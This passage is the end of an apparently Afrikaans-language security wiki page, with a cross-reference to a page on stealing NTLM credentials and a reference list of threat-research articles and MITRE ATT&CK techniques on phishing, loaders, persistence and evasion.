Gaan die bladsy oor **plekke waar NTLM-aanmeldbesonderhede gesteel word** na:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [HTB Job – LibreOffice-makro → IIS-webshell → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – ZipLine-veldtog: ’n Gesofistikeerde uitvissingaanval wat Amerikaanse maatskappye teiken](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la Mode: Nasporing van Dropping Elephant se handelswyses deur ’n China-tema-laaiketting](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Kaping van die TypeLib – Nuwe COM-volhardingstegniek (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – PhantomVAI Loader lewer ’n verskeidenheid inligtingstelers](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – Steganografie (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – Prosesuitholling (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – Uitvoering via vertroude ontwikkelaarhulpmiddels: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: Microsoft Management Console vir aanvanklike toegang en ontduiking](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Microsoft Security Blog – Bedreigingsakteurs buit belastingseisoen uit om belastingtema-uitvissingveldtogte te loods](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – UAT-11587-afleweringsketting en Antino-agterdeur](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER brei sy arsenaal uit met PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - ftp-opdrag](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - Pasgemaakte aksietipe 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - Pasgemaakte aksie se terugkeer-verwerkingsopsies](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag: Orke by die grens (witskrif)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research - Gorbag: Orke by die grens oes intelligensie uit Oekraïne](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
